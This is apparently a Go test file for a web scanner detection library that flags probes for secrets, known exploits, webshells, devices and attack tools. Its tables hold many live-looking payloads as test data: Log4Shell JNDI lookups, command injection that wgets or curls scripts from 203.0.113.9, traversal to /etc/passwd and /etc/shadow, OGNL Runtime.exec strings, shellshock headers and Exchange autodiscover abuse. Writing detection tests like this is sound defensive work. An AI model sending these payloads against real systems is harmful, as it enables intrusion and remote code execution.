package scanner

import (
	"net/http"
	"regexp"
	"slices"
	"strings"
	"testing"
)

const (
	uaChrome    = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36"
	uaGooglebot = "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; Googlebot/2.1; +http://www.google.com/bot.html) Chrome/135.0.0.0 Safari/537.36"
)

// universal are the groups a site can switch on whatever software it runs.
var universal = []string{GroupSecrets, GroupExploits, GroupTools, GroupWebshells, GroupDevices}

// matching returns the IDs of the rules of the groups the request matches; no groups are all.
func matching(r *Request, groups ...string) []string {
	var ids []string
	for i := range Rules {
		if (len(groups) == 0 || slices.Contains(groups, Rules[i].Group)) && r.Matches(&Rules[i]) {
			ids = append(ids, Rules[i].ID)
		}
	}
	return ids
}

func header(name, value string) http.Header {
	h := http.Header{}
	h.Set(name, value)
	return h
}

func TestLibrary(t *testing.T) {
	id := regexp.MustCompile(`^[a-z]+\.[a-z0-9_]+$`)
	seen := make(map[string]bool)
	inGroup := make(map[string]int)
	for _, rule := range Rules {
		if !id.MatchString(rule.ID) || !strings.HasPrefix(rule.ID, rule.Group+".") {
			t.Errorf("rule %q of group %q is not named <group>.<name>", rule.ID, rule.Group)
		}
		if seen[rule.ID] {
			t.Errorf("%s is in the library twice", rule.ID)
		}
		seen[rule.ID] = true
		inGroup[rule.Group]++
		if !IsGroup(rule.Group) {
			t.Errorf("%s: %q is not in Groups", rule.ID, rule.Group)
		}
		if strings.TrimSpace(rule.Description) == "" {
			t.Errorf("%s has no description", rule.ID)
		}
		if !IsRule(rule.ID) || IsGroup(rule.ID) {
			t.Errorf("%s: IsRule = %v, IsGroup = %v", rule.ID, IsRule(rule.ID), IsGroup(rule.ID))
		}
	}
	for _, group := range Groups {
		if inGroup[group] == 0 {
			t.Errorf("group %s has no rule", group)
		}
		if IsRule(group) {
			t.Errorf("group %s is taken for a rule", group)
		}
	}
	for _, name := range []string{"", "secrets.", "secrets.nope", "Secrets", "SECRETS.ENV"} {
		if IsGroup(name) || IsRule(name) {
			t.Errorf("%q is taken for a group or a rule", name)
		}
	}
}

// What scanners send. Every rule of the library is in the table.
func TestScannersAreFound(t *testing.T) {
	uris := map[string][]string{
		"secrets.env": {
			"/.env", "/.ENV", "//.env", "///.env", "/%2eenv", "/%2Eenv", "/%252eenv", "/.%65nv", "/api/.env", "/app//config/.env",
			"/.env.local", "/.env.bak", "/.env.production", "/laravel/.env.save", "/.env.old/", "/.env~", "/.env_backup", "/.env-prod", "/.envrc", "/.env%00", "/.env%20", "/.env;.css", "/.env.production.bak", "/.env.production.local", "/.env.txt", "/.env.swo", "/.env.zip", "/.env.1", "/app/.env_old", "/.ENV-DEV", "/.env?x=1", "/.env/", "/x%2f.env",
		},
		"secrets.vcs":      {"/.git/config", "/.git/HEAD", "/.GIT/config", "/%2egit/config", "/%252e%2567it/config", "/blog/.git/index", "/.git", "/.svn/entries", "/.svn/wc.db", "/.hg/store", "/.bzr/README"},
		"secrets.keys":     {"/.ssh/id_rsa", "/.aws/credentials", "/.kube/config", "/id_rsa", "/backup/id_ed25519", "/.git-credentials", "/.npmrc", "/.pypirc", "/%2eaws/config"},
		"secrets.dotfiles": {"/.htpasswd", "/.htaccess", "/static/.HTACCESS", "/.bash_history", "/~root/.bashrc"},
		"secrets.backups": {
			"/wp-config.php.bak", "/wp-config.php.bak/", "/wp-config.php~", "/wp-config.txt", "/wp-config.old", "/blog/wp-config.php.orig", "/wp-config.php.1", "/wp-config.zip", "/wp-config.tar.gz", "/wp-config.php.swp", "/.wp-config.php.swp", "/config.php.bak", "/config.php~",
			"/blog/configuration.php.bak", "/config/database.yml", "/dump.sql", "/backup.SQL", "/backup/db.sql.gz", "/web.config.bak",
		},
		"exploits.traversal": {
			"/../../../../etc/passwd", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "/%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/..%252f..%252f..%252fetc%252fpasswd",
			"/static/..%5c..%5c..%5cwindows%5cwin.ini", "/download?file=../../../../etc/passwd", "/download?file=..%2F..%2Fetc%2Fshadow",
			"/download?file=..%252f..%252fetc%252fpasswd", "/index?page=../../../proc/self/environ", "/etc/passwd", "//etc/shadow", "/proc/self/environ", "/%2fetc%2fpasswd", "/etc/passwd/", "/a/../etc/shadow", "/cgi-bin/.%2e/.%2e/etc/passwd", "/x?f=..\\..\\windows\\win.ini", "/x?f=..%5C..%5Cetc%5Cpasswd", "/x?f=../win.ini", "/x?f=....//....//etc/passwd", "/x?f=..//..//etc/passwd", "/....//....//etc/passwd", "/icons/..//..//etc/passwd", "/x?f=..\\..\\boot.ini",
		},
		"exploits.log4shell": {
			"/?x=${jndi:ldap://203.0.113.9/a}", "/?x=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%2Fa%7D", "/$%7BJNDI:dns://x.example/a%7D",
			"/?x=${${::-j}${::-n}${::-d}${::-i}:rmi://x.example/a}", "/?x=${${env:X:-j}ndi:ldap://x.example/a}", "/?x=${${lower:j}ndi:ldap://x.example/a}", "/?x=${${upper:j}ndi:ldap://x.example/a}", "/?x=${${lower:j}${lower:n}di:ldap://x.example/a}", "/?x=%24%7B%24%7BLOWER:j%7Dndi:ldap://x.example/a%7D", "/?x=%24%7B%24%7Benv:X:-j%7Dndi%7D",
		},
		"exploits.ognl": {
			"/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%29%29%7D/",
			"/index.action?redirect:%24%7B%23_memberAccess%5B%22x%22%5D%3Dtrue%7D", "/x?redirect=${@java.lang.Runtime@getRuntime().exec(1)}",
		},
		"exploits.spring": {
			"/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x", "/login?class.classLoader.URLs%5B0%5D=x",
			"/?class.module.classLoader%5BDefaultAssertionStatus%5D=x",
		},
		"exploits.phpunit": {"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/laravel/vendor/phpunit/src/Util/PHP/EVAL-STDIN.php"},
		"exploits.php_cgi": {
			"/index.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input", "/php-cgi/php-cgi.exe?%ADd+allow_url_include%3D1+%ADd+auto_prepend_file%3Dphp://input",
			"/?%2dd+auto_prepend_file%3dphp://input", "/hello.world?%25ADd+allow_url_include%3d1",
		},
		"exploits.thinkphp": {
			`/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=md5`, `/index.php?s=index/think\app/invokefunction&function=phpinfo`, "/?s=index/think%5Capp/invokefunction", "/?s=index/%5Cthink%5CContainer/invokefunction",
			`/index.php/Index/\think\Request/input`, "/index.php?lang=../../../../usr/local/lib/php/pearcmd&+config-create+/<?=1?>+/tmp/x.php",
		},
		"exploits.laravel": {"/_ignition/execute-solution", "/public/_ignition/execute-solution", "/_Ignition//execute-solution"},
		"exploits.exchange": {
			"/autodiscover/autodiscover.json?@evil.example/powershell/?Email=autodiscover/autodiscover.json%3F@evil.example",
			"/autodiscover/autodiscover.json?a@b.example/mapi/nspi/", "/autodiscover/autodiscover.json?@x.example/EWS/exchange.asmx",
			"/autodiscover/autodiscover.json/@x.example/PowerShell/",
		},
		"exploits.command": {
			"/cgi-bin/x.cgi?ip=127.0.0.1;wget+http://203.0.113.9/a.sh", "/ping?ip=1%3Bcurl%20http://203.0.113.9/a", "/x?a=1|wget+http://203.0.113.9/a", "/x?a=1%7Ccurl%20http://203.0.113.9/a", "/x?a=1;WGET%2Bhttp://203.0.113.9/a", "/x?a=cat${IFS}/x", "/a;wget%20http://203.0.113.9/a",
		},
		"webshells.names":  {"/alfa.php", "/wp-content/uploads/WSO.php", "/c99.php", "/images/r57.php?x=1", "/ALFA_DATA/alfacgiapi/perl.alfa", "/alfa.php/", "/webshell.php"},
		"devices.routers":  {"/HNAP1", "/HNAP1/", "/hnap1/x", "//HNAP1", "/boaform/admin/formLogin", "/GponForm/diag_Form?images/", "/cgi-bin/luci/;stok=/locale", "/goform/set_LimitClient_cfg", "/setup.cgi?next_file=netgear.cfg", "/picsdesc.xml"},
		"devices.vpn":      {"/remote/fgt_lang?lang=/../../x", "/dana-na/auth/url_default/welcome.cgi", "/+CSCOE+/logon.html", "/%2BCSCOE%2B/logon.html", "/remote/logincheck", "/global-protect/portal/css/login.css", "/tmui/login.jsp", "/mgmt/tm/util/bash", "/global-protect/login.esp", "/vpns/portal/scripts/newbm.pl", "/sslvpn_logon.shtml"},
		"wordpress.paths":  {"/wp-login.php", "/WP-Login.php", "/blog/wp-admin/setup-config.php", "/wp-content/plugins/x/readme.txt", "/wp-includes/wlwmanifest.xml", "/2019/wlwmanifest.xml", "/wp-json/wp/v2/users", "/wp%2dadmin/"},
		"wordpress.xmlrpc": {"/xmlrpc.php", "//xmlrpc.php?rsd", "/blog/XMLRPC.php"},
		"panels.database":  {"/phpmyadmin/", "/phpMyAdmin/index.php", "/phppgadmin/", "/tools/adminer.php", "/%70hpmyadmin/"},
		"panels.java":      {"/manager/html", "/actuator/env", "/api/actuator/heapdump", "/jolokia/list", "/console/login/LoginForm.jsp", "/wls-wsat/CoordinatorPortType", "/solr/admin/info/system"},
		"panels.debug":     {"/phpinfo.php", "/test/info.php", "/server-status", "/server-status?auto", "/_profiler/phpinfo", "/_debugbar/open", "/telescope/requests", "/elmah.axd", "/debug/default/view?panel=config"},
		"stack.php":        {"/index.php", "/a.PHP", "/a.php/b", "/x/y.phtml", "/x.php5?a=b"},
		"stack.asp":        {"/default.aspx", "/a.asp", "/x.ashx?id=1", "/ws/x.asmx", "/ScriptResource.axd"},
		"stack.jsp":        {"/index.jsp", "/struts2/INDEX.JSP", "/a.jspx/b"},
		"stack.cgi":        {"/cgi-bin/test", "/cgi-bin/", "/x/status.cgi"},
	}
	agents := map[string][]string{
		"tools.attack": {
			"sqlmap/1.7.2#stable (https://sqlmap.org)", "SQLMAP/1.0", "Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
			"Nuclei - Open-source project (github.com/projectdiscovery/nuclei)", "WPScan v3.8.22 (https://wpscan.com/wordpress-security-scanner)", "gobuster/3.6", "feroxbuster/2.10.0",
			"Fuzz Faster U Fool v2.0.0", "DirBuster-1.0-RC1", "Hello, World", " hello, world ", "Mozilla/5.0 (compatible; Nessus SOAP)", "python nuclei", "nuclei-v3", "Mozilla/5.0 (compatible; l9explore/1.2.2)", "ZmEu",
		},
		"tools.survey": {
			"Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "Mozilla/5.0 zgrab/0.x", "masscan/1.3 (https://github.com/robertdavidgraham/masscan)",
			"Expanse, a Palo Alto Networks company, searches across the global IPv4 space multiple times per day", "Mozilla/5.0 (compatible; InternetMeasurement/1.0; +https://internet-measurement.com/)",
		},
	}
	headers := map[string][]http.Header{
		"exploits.log4shell": {
			header("X-Api-Version", "${jndi:ldap://203.0.113.9/a}"), header("Referer", "${JNDI:LDAP://203.0.113.9/a}"), header("Cookie", "a=${${env:X:-j}ndi:dns://x.example}"), header("Cookie", "a=${${lower:j}ndi:dns://x.example}"),
			header("X-Forwarded-For", "${${::-j}ndi:rmi://x.example/a}"),
		},
		"exploits.shellshock": {header("Referer", "() { :; }; echo; /bin/id"), header("Cookie", "() { _; } >_[$($())] { id; }"), header("X-Test", "  () { :;}; id")},
		"exploits.ognl":       {header("Content-Type", "%{(#_='multipart/form-data').(#_memberAccess=#dm).(@java.lang.Runtime@getRuntime())}")},
	}
	agents["exploits.log4shell"] = []string{"${jndi:ldap://203.0.113.9/a}", "Mozilla/5.0 ${JnDi:dns://x.example/a}"}
	agents["exploits.shellshock"] = []string{"() { :;}; /bin/bash -c 'id'"}

	for i := range Rules {
		rule := &Rules[i]
		if len(uris[rule.ID])+len(agents[rule.ID])+len(headers[rule.ID]) == 0 {
			t.Errorf("no request for %s", rule.ID)
		}
		for _, uri := range uris[rule.ID] {
			if !New(uri, uaChrome, nil).Matches(rule) {
				t.Errorf("%s does not match %s", rule.ID, uri)
			}
		}
		for _, ua := range agents[rule.ID] {
			if !New("/", ua, nil).Matches(rule) {
				t.Errorf("%s does not match User-Agent %q", rule.ID, ua)
			}
		}
		for _, h := range headers[rule.ID] {
			if !New("/", uaChrome, h).Matches(rule) {
				t.Errorf("%s does not match headers %v", rule.ID, h)
			}
		}
	}
	for _, table := range []map[string][]string{uris, agents} {
		for id := range table {
			if !IsRule(id) {
				t.Errorf("the table names %s, which is not a rule", id)
			}
		}
	}
}

// ordinaryURIs belong to no rule of any group.
var ordinaryURIs = []string{
	"/", "", "/index.html", "/robots.txt", "/favicon.ico", "/sitemap.xml", "/ads.txt", "/manifest.json", "/sw.js", "/apple-touch-icon.png",
	"/.well-known/acme-challenge/x", "/.well-known/security.txt", "/.well-known/assetlinks.json", "/.well-known/openid-configuration", "/.well-known/change-password",
	// Names that come close to a secret.
	"/blog/my.environment", "/static/app.env.js", "/env", "/env.js", "/env.json", "/api/env", "/.environment", "/blog/what-is-a-.env-file", "/threads/how-to-write-a-.env.123/",
	"/docs/git/config", "/user/repo.git/info/refs?service=git-upload-pack", "/user/repo.git/HEAD", "/user/repo.git/git-upload-pack", "/user/repo/.github/workflows/ci.yml",
	"/user/repo/.gitignore", "/user/repo/.gitattributes", "/user/repo/.gitlab-ci.yml", "/git/", "/svn/trunk/a.c", "/ssh/", "/aws/credentials", "/docs/ssh/id_rsa.html", "/docs/htaccess", "/tags/.net",
	"/config.json", "/config.php.html", "/settings", "/downloads/database.sql.html", "/backup", "/docs/dump.sql-explained", "/files/my-data.sql", "/datasets/x/data.sql", "/wp-config-guide", "/blog/wp-config.html", "/blog/wp-config.html/", "/docs/wp-config.md", "/tutorials/wp-config.php-explained", "/wp-config.example",
	"/blog/.env-files-explained", "/docs/.env.md", "/.env.html", "/.env.js", "/.env.d.ts", "/.env.ts", "/.env.local.example", "/.env.prod.example", "/.env-local.sample", "/.env_guide", "/.env-production-setup",
	"/.env.example", "/user/repo/src/branch/main/.env.example", "/.env.sample", "/.env.template", "/.env.dist", "/.env.defaults", "/.env2", "/.envoy", "/.environment/x", "/.DS_Store", "/dav/files/u/.DS_Store",
	// Names that come close to an exploit.
	"/a/../b", "/../", "/docs/../index.html?next=../home", "/search?q=etc/passwd", "/search?q=/etc/passwd", "/search?q=%2Fetc%2Fpasswd", "/search?q=/etc/shadow+permissions", "/blog/etc-passwd-explained", "/wiki/etc/passwd", "/wiki//etc/passwd", "/man/etc/shadow.5", "/docs/proc/self/environ", "/redirect?to=../docs/etc/passwd-guide", "/go?to=../wiki/etc/passwd", "/docs/../wiki/etc/passwd", "/edit?file=../src/win.ini", "/search?q=boot.ini+../", "/etc/passwd.html",
	"/search?q=win.ini", "/search?q=../", "/search?q=proc/self/environ",
	"/search?q=chmod+777", "/search?q=wget+http", "/search?q=curl+https://example.com", "/search?q=how+to+wget+http://example.com/file", "/search?q=a;b", "/search?q=a|b", "/x?a=1;b=2", "/?cmd=wget&url=http://example.com",
	"/search?q=jndi", "/search?q=log4j+jndi:ldap", "/search?q=${name}", "/search?q=%24%7Bname%7D", "/search?q={a:1}", "/api?filter=%7B%22a%22%3A%7B%22b%22%3A1%7D%7D",
	"/search?q=function()+{", "/search?q=java.lang.Runtime", "/search?q=java.lang.ProcessBuilder", "/api/java.lang.ProcessBuilder.html", "/search?q=@java.lang.Runtime@", "/search?q=${upper:x}", "/x?tpl=${${a}}", "/x?tpl=%24%7B%24%7Ba%7D%7D", "/x?tpl=${a:-b}", "/search?q=$%7Blower:x%7D",
	"/search?q=cd+/tmp+%26%26+wget+https://example.com/a", "/search?q=apt+install+x+;+curl+https://example.com", "/search?q=curl+-s+|+wget+http://example.com", "/search?q=%60wget+https://example.com%60",
	"/search?q=sh+-c+%22$(curl+-fsSL+https://example.com/install.sh)%22", "/search?q=sh+-c+%22$(wget+https://example.com/install.sh)%22", "/search?q=a;+wget+http://example.com", "/search?q=classloader", "/api?class=module", "/?class.name=x", "/search?q=allow_url_include", "/search?q=auto_prepend_file", "/?-d", "/?-1", "/list?-sort=allow",
	"/search?q=thinkphp+invokefunction", "/search?q=pearcmd", "/_ignition/health-check", "/docs/eval-stdin", "/search?q=eval-stdin.php",
	"/autodiscover/autodiscover.xml", "/Autodiscover/Autodiscover.xml", "/autodiscover/autodiscover.json?Email=user@example.com&Protocol=ActiveSync&RedirectCount=1",
	"/autodiscover/autodiscover.json/v1.0/user@example.com?Protocol=Ews", "/autodiscover/autodiscover.json/v1.0/user%40example.com?Protocol=AutodiscoverV1", "/ews/Exchange", "/powershell/docs", "/mapi/emsmdb/?MailboxId=a@example.com",
	// Names that come close to a shell or a device.
	"/api/v1/shell", "/shell", "/shell.html", "/docs/shell.php-functions", "/cmd", "/alfa", "/alfa/romeo", "/c99", "/search?file=c99.php", "/bypass",
	"/remote", "/remote/jobs", "/remote/login", "/vpn", "/vpn/", "/vpn/pricing", "/docs/vpns/", "/vpns/", "/vpns/best-vpns-2026", "/vpn/index.html", "/global-protect/review", "/global-protect/", "/dana-na", "/tmui/", "/mgmt/tm/", "/docs/HNAP1", "/hnap1-explained", "/goform-builder", "/boaforms", "/setup.cgi-guide", "/remote/logincheck-help", "/form/", "/goforms/", "/management", "/setup", "/global", "/mgmt/", "/luci",
	// Names that come close to the software of a site.
	"/wp", "/wp-theme-demo", "/blog/wp-content-explained", "/wordpress", "/tags/wp-cli", "/xmlrpc", "/manager", "/manager/", "/docs/manager/htm", "/actuator", "/actuator/health", "/actuator/info", "/console/", "/status", "/profiler", "/telescope", "/telescope/", "/telescope/reviews", "/server-status-page", "/server-info-guide", "/_profilers", "/tags/pma", "/pma/", "/myadmin", "/dbadmin",
	"/u/john.do", "/u/john.action", "/sites/shop.do", "/login.do",
	"/phpinfo", "/info", "/debug", "/php", "/tags/php", "/tags/asp.net", "/tags/node.js", "/users/j.doe", "/release/v1.2.3", "/cgi", "/action", "/do", "/index.phpx", "/a.php.html", "/threads/index.php-problem.5/",
	"/threads/how-to-use-curl.123/", "/threads/sqlmap-tutorial.99/", "/search?q=nikto", "/search?q=index.php", "/page?file=a.php", "/go?to=/wp-admin/",
	// Escapes that are not valid, that are cut short, and characters outside ASCII.
	"/100%", "/100%25", "/%", "/%2", "/%zz", "/a%2", "/search?q=100%+real", "/search?q=%25", "/search?q=%2525", "/%E6%96%87%E7%AB%A0/%E6%B5%8B%E8%AF%95", "/文章/测试", "/search?q=%E6%BC%8F%E6%B4%9E%E6%89%AB%E6%8F%8F", "/caf%E9", "/?%E4%BD%A0%E5%A5%BD",
	"//", "///a///b", "/a//b", "*", "/a?b?c", "/a#.env", "/?", "/a.", "/a/.", "/a/..", "/...", "/.", "/~user/", "/@user/post", "/a:b", "/a;jsessionid=1F2E", "/x/$count", "/items(1)/name",
	"/cdn-cgi/trace", "/_next/static/chunks/app.js", "/_nuxt/entry.js", "/graphql?query=%7Buser%28id%3A1%29%7Bname%7D%7D", "/socket.io/?EIO=4&transport=polling",
	"/login?return=https%3A%2F%2Fexample.com%2Fa%3Fb%3Dc%26d%3De", "/oauth/callback?code=4%2F0AX4&state=%7B%22r%22%3A%22%2F%22%7D", "/img?url=https://cdn.example.com/a/../b.png&w=640",
	"/?utm_source=x&utm_medium=y&fbclid=IwAR0abc-_", "/data:image/png;base64,iVBORw0KGgo=",
}

func TestOrdinaryURIsMatchNothing(t *testing.T) {
	for _, uri := range ordinaryURIs {
		r := New(uri, uaChrome, nil)
		if got := matching(r); len(got) != 0 {
			t.Errorf("%q matches %v", uri, got)
		}
		if got := r.First(); got != "" {
			t.Errorf("First(%q) = %q", uri, got)
		}
	}
}

// The pages of the software a site runs match the group for sites without it, and no other.
func TestSoftwareMatchesOnlyItsOwnGroup(t *testing.T) {
	for uri, want := range map[string]string{
		"/index.php?threads/x.1/":                                "stack.php",
		"/index.php?threads/how-to-use-curl.123/page-2":          "stack.php",
		"/index.php?threads/%E6%B5%8B%E8%AF%95.1/&amp=1":         "stack.php",
		"/admin.php?tools/phpinfo":                               "stack.php",
		"/index.php?s=/home/index/index":                         "stack.php",
		"/forum.php?mod=viewthread&tid=1":                        "stack.php",
		"/config.php":                                            "stack.php",
		"/index.php/apps/files/?dir=/":                           "stack.php",
		"/ajax.php?-1":                                           "stack.php",
		"/wp-login.php?redirect_to=%2Fwp-admin%2F&reauth=1":      "wordpress.paths stack.php",
		"/wp-admin/admin-ajax.php?action=heartbeat":              "wordpress.paths stack.php",
		"/wp-config.php":                                         "wordpress.paths stack.php",
		"/wp-content/themes/x/style.css?ver=6.5":                 "wordpress.paths",
		"/wp-json/oembed/1.0/embed?url=https%3A%2F%2Fa.b%2Fc":    "wordpress.paths",
		"/xmlrpc.php":                                            "wordpress.xmlrpc stack.php",
		"/phpmyadmin/index.php?route=/sql&db=x":                  "panels.database stack.php",
		"/actuator/env":                                          "panels.java",
		"/server-status":                                         "panels.debug",
		"/phpinfo.php":                                           "panels.debug stack.php",
		"/WebResource.axd?d=abc&t=1":                             "stack.asp",
		"/Account/Login.aspx?ReturnUrl=%2f":                      "stack.asp",
		"/user/login.do;jsessionid=ABC?next=/":                   "",
		"/user/login.jsp":                                        "stack.jsp",
		"/cmd.php?cmd=login_form&server_id=1":                    "stack.php",
		"/shell.php":                                             "stack.php",
		"/bypass.php":                                            "stack.php",
		"/byp.php":                                               "stack.php",
		"/remote.php/dav/files/u/.DS_Store":                      "stack.php",
		"/cgi-bin/mailman/listinfo":                              "stack.cgi",
		"/cgi-bin/printenv.pl":                                   "stack.cgi",
		"/owa/auth/logon.aspx?url=https%3A%2F%2Fm.example%2Fowa": "stack.asp",
		"/EWS/Exchange.asmx":                                     "stack.asp",
	} {
		r := New(uri, uaChrome, nil)
		if got := matching(r, universal...); len(got) != 0 {
			t.Errorf("%s matches %v", uri, got)
		}
		if got := strings.Join(matching(r), " "); got != want {
			t.Errorf("%s matches %q, want %q", uri, got, want)
		}
	}
}

// Browsers, crawlers and the HTTP libraries applications are written with are not tools.
func TestOrdinaryAgentsMatchNothing(t *testing.T) {
	for _, ua := range []string{
		uaChrome, uaGooglebot, "", "-", "Mozilla/5.0",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:147.0) Gecko/20100101 Firefox/147.0",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36 Edg/135.0.0.0",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
		"Mozilla/5.0 (Linux; Android 14; 23127PN0CC Build/UKQ1.230804.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Mobile Safari/537.36 XWEB/1160117 MMWEBSDK/20240301 MicroMessenger/8.0.48.2580(0x28003036) WeChat/arm64 Weixin NetType/WIFI Language/zh_CN ABI/arm64",
		"Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)", "Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)",
		"Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)", "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)",
		"facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)", "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)", "Mozilla/5.0 (compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)",
		"python-httpx/0.27", "python-requests/2.32.3", "Python/3.12 aiohttp/3.9.5", "curl/8.5.0", "Wget/1.21.4", "Go-http-client/1.1", "Go-http-client/2.0", "okhttp/4.12.0", "axios/1.7.2", "node-fetch", "undici", "Java/17.0.2",
		"Apache-HttpClient/4.5.14 (Java/17.0.2)", "PostmanRuntime/7.39.0", "Dart/3.4 (dart:io)", "PHP/8.3", "GuzzleHttp/7", "git/2.45.0", "libwww-perl/6.77", "WordPress/6.5; https://blog.example.com", "Hello World", "NucleicAcid/1.0", "Arachnida/1.0", "Commixer/2", "MyApp/1.0 (Nessuss)", "Mozilla/5.0 (Linux; Android 12; ShodanPhone)", "Leakixy/1.0", "hello, world/1.0",
		"FeedFetcher-Google; (+http://www.google.com/feedfetcher.html)", "Tiny Tiny RSS/23.05 (https://tt-rss.org/)", "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.17328; Pro)", "SomeApp/1.0 {build:12}",
	} {
		if got := matching(New("/", ua, header("User-Agent", ua))); len(got) != 0 {
			t.Errorf("User-Agent %q matches %v", ua, got)
		}
	}
}

func TestOrdinaryHeadersMatchNothing(t *testing.T) {
	for _, h := range []http.Header{
		nil,
		header("Cookie", `prefs={"theme":"dark","n":{"a":1}}; sid=abc`),
		header("Cookie", `s={}; f=function(){return 1}; t={a}`),
		header("Cookie", `prefs=%7B%22theme%22%3A%22dark%22%7D`),
		header("Cookie", `tpl=${name}; price=$5; x=()`),
		header("Cookie", `t=${${a}}`),
		header("X-Template", `${name:-default}`),
		header("Cookie", `cb=function() {return 1}`),
		header("X-Snippet", `{"code":"function a() {}"}`),
		header("Cookie", `a=${upper:x}; b=${lower:y}`),
		header("Authorization", `Bearer {token}`),
		header("X-Request-Context", `{"class":"java.lang.String","runtime":"java.lang.Runtime"}`),
		header("Baggage", `sentry-trace={abc}`),
		header("If-None-Match", `"{9A1B2C3D-0000-0000-0000-000000000000},1"`),
		header("Next-Router-State-Tree", `["",{"children":["__PAGE__",{}]},null,null,true]`),
		header("Referer", "https://example.com/search?q=/etc/passwd"),
		header("Referer", "https://example.com/.env"),
		header("Nel", `{"report_to":"x","max_age":604800}`),
		// What the connector says about the request is not a header the client sent.
		header("Torii-URI", "/?x=${jndi:ldap://x}"),
	} {
		if got := matching(New("/", uaChrome, h)); len(got) != 0 {
			t.Errorf("headers %v match %v", h, got)
		}
	}
}

// The library is tried in order, whichever part of the request a rule looks at.
func TestFirst(t *testing.T) {
	r := New("/.git/.env", "sqlmap/1.7", nil)
	if got := r.First(); got != "secrets.env" {
		t.Errorf("First = %q, want secrets.env", got)
	}
	if got := r.First(); got != "secrets.env" {
		t.Errorf("the second call = %q, want secrets.env", got)
	}
	if got := New("/wp-login.php", "sqlmap/1.7", nil).First(); got != "tools.attack" {
		t.Errorf("First = %q, want tools.attack", got)
	}
}

func BenchmarkFirst(b *testing.B) {
	browser := http.Header{}
	for name, value := range map[string]string{
		"User-Agent": uaChrome, "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8", "Accept-Language": "en-US,en;q=0.9",
		"Accept-Encoding": "gzip, deflate, br, zstd", "Cookie": "xf_user=1%2Cabc; xf_session=0123456789abcdef; xf_csrf=abcdefgh", "Referer": "https://example.com/forums/general.2/",
		"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document", "Torii-Scheme": "https", "Torii-Client-Ip": "203.0.113.5",
	} {
		browser.Set(name, value)
	}
	for _, bench := range []struct{ name, uri string }{
		{"plain", "/threads/how-to-use-curl.123/page-2?order=date"},
		{"escaped", "/threads/%E6%B5%8B%E8%AF%95.123/?q=%E6%BC%8F%E6%B4%9E+scan"},
	} {
		b.Run(bench.name, func(b *testing.B) {
			b.ReportAllocs()
			for b.Loop() {
				if New(bench.uri, uaChrome, browser).First() != "" {
					b.Fatal("matched")
				}
			}
		})
	}
}
